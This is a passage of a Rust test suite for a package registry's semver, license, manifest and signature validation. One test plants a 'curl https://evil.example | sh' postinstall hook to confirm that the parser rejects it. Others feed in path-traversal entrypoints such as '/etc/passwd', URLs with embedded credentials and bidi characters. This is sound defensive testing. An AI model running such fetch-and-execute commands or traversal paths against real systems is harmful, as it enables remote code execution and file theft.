        assert_eq!(classify_semver_update(&v100, &v101), SemverUpdate::Patch);
        assert_eq!(classify_semver_update(&v100, &v120), SemverUpdate::Minor);
        assert_eq!(classify_semver_update(&v120, &v200), SemverUpdate::Major);

        // Leading zeros rejected
        assert!(parse_semver("01.0.0").is_err());
        assert!(parse_semver("1.02.0").is_err());
        assert!(parse_semver("1.0.0-01").is_err());
        assert!(parse_semver("v1.0.0").is_err());
    }

    #[test]
    fn open_spdx_license_checks() {
        assert!(is_open_spdx_license("MIT"));
        assert!(is_open_spdx_license("Apache-2.0"));
        assert!(is_open_spdx_license("CC-BY-4.0"));
        assert!(is_open_spdx_license("CC0-1.0"));
        assert!(is_open_spdx_license("MIT OR Apache-2.0"));
        assert!(is_open_spdx_license("(MIT OR Apache-2.0)"));
        assert!(!is_open_spdx_license("UNLICENSED"));
        assert!(!is_open_spdx_license("PROPRIETARY"));
        assert!(!is_open_spdx_license("CC-BY-NC-4.0"));
        assert!(!is_open_spdx_license("LicenseRef-custom"));
        assert!(!is_open_spdx_license("MIT OR "));
    }

    #[test]
    fn manifest_parses_valid_and_blocks_postinstall_http_and_traversal() {
        let valid = format!(
            r#"{{
                "format": "xpscapes-pkg@1",
                "name": "ambient-swell",
                "kind": "expression",
                "version": "1.2.3",
                "title": "Ambient Swell",
                "description": "Reusable Pal Lisp envelope expression.",
                "runtime": "pal",
                "license": "MIT OR Apache-2.0",
                "attribution": {{
                    "author": "Ada Lovelace",
                    "person": "{}",
                    "sources": [
                        {{
                            "label": "Field Recording Pack",
                            "author": "Open Audio",
                            "url": "https://commons.example.org/pack",
                            "license": "CC-BY-4.0"
                        }}
                    ]
                }},
                "tags": ["ambient", "envelope"],
                "capabilities": ["audio/synth"],
                "references": [
                    {{
                        "kind": "docs",
                        "title": "Pal Signal Guide",
                        "url": "https://docs.example.org/pal-signals",
                        "publisher": "XP Scapes Docs"
                    }},
                    {{
                        "kind": "package",
                        "title": "Base Math",
                        "ref": "@core/math-utils"
                    }}
                ],
                "dependencies": {{
                    "@core/math-utils": "^1.0.0"
                }},
                "entrypoints": {{
                    "pal": "expressions/swell.pal"
                }},
                "requires": {{
                    "scapeCore": "^2.0.0"
                }}
            }}"#,
            sample_keylog()
        );
        let parsed = read_package_manifest_json(&valid).unwrap();
        assert_eq!(parsed.name, "ambient-swell");
        assert_eq!(parsed.kind, PackageKind::Expression);
        assert_eq!(parsed.references.len(), 2);

        // Blocks `postinstall` / `scripts` unknown fields!
        let with_postinstall = valid.replace(
            "\"tags\":",
            "\"postinstall\": \"curl https://evil.example | sh\", \"tags\":",
        );
        let err = read_package_manifest_json(&with_postinstall).unwrap_err();
        assert!(err.message().contains("postinstall"));

        // Blocks non-HTTPS URLs & embedded credentials!
        let with_http = valid.replace("https://docs.example.org", "http://docs.example.org");
        assert!(read_package_manifest_json(&with_http).is_err());

        let with_creds = valid.replace(
            "https://docs.example.org",
            "https://user:pass@docs.example.org",
        );
        assert!(read_package_manifest_json(&with_creds).is_err());

        // Blocks path traversal in entrypoints!
        let with_traversal = valid.replace("expressions/swell.pal", "../secret.pal");
        assert!(read_package_manifest_json(&with_traversal).is_err());

        let with_abs = valid.replace("expressions/swell.pal", "/etc/passwd");
        assert!(read_package_manifest_json(&with_abs).is_err());

        // Blocks bidi control characters!
        let with_bidi = valid.replace("Ambient Swell", "Ambient \u{202E}Swell");
        assert!(read_package_manifest_json(&with_bidi).is_err());
    }

    #[test]
    fn package_record_roundtrip_genesis_id_and_verify_before_parse() {
        let body = PackageRecordBody {
            v: 1,
            kind: "package".into(),
            package: None,
            sequence: 0,
            previous: None,
            author: sample_keylog(),
            name: "ambient-skill".into(),
            package_kind: PackageKind::Skill,
            version: "0.1.0".into(),
            title: "Ambient Skill".into(),
            description: "Guide for composing ambient Pal scenes.".into(),
            runtime: PackageRuntime::Markdown,
            license: "CC-BY-4.0".into(),
            tree: sample_tree_id(),
            manifest: sample_sha256_id(),
            attribution: PackageAttribution {
                author: "Studio Author".into(),
                person: Some(sample_keylog()),
                sources: vec![],
            },
            tags: Some(vec!["ambient".into(), "pal".into()]),
            issued: "2026-06-01T00:00:00Z".into(),
        };
        let bytes = encode_package_record(&body).unwrap();
        let derived = derive_package_id(&bytes);
        assert!(is_package_id(&derived));

        let decoded = read_package_record(&bytes).unwrap();
        assert_eq!(decoded.package, derived);
        assert_eq!(decoded.body.name, "ambient-skill");
        assert_eq!(decoded.body.package_kind, PackageKind::Skill);

        // Tampered bytes with bad signature fail at 403 (verify-before-parse), NOT 400!
        let bad_stmt = SignedPackageStatement {
            record_bytes_base64: encode_base64(b"NOT_CANONICAL_CSEXP1"),
            signer: PackageSigner {
                key: "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl"
                    .into(),
                keylog: sample_keylog(),
                signature: "-----BEGIN SSH SIGNATURE-----\nAAAA\n-----END SSH SIGNATURE-----"
                    .into(),
            },
        };
        let now_ms = parse_iso_ms("2026-06-02T00:00:00Z", "now").unwrap();
        let err = verify_signed_package_statement(&bad_stmt, None, now_ms, true, |_| None)
            .unwrap_err();
        assert_eq!(err.http_status(), 403);
    }
}
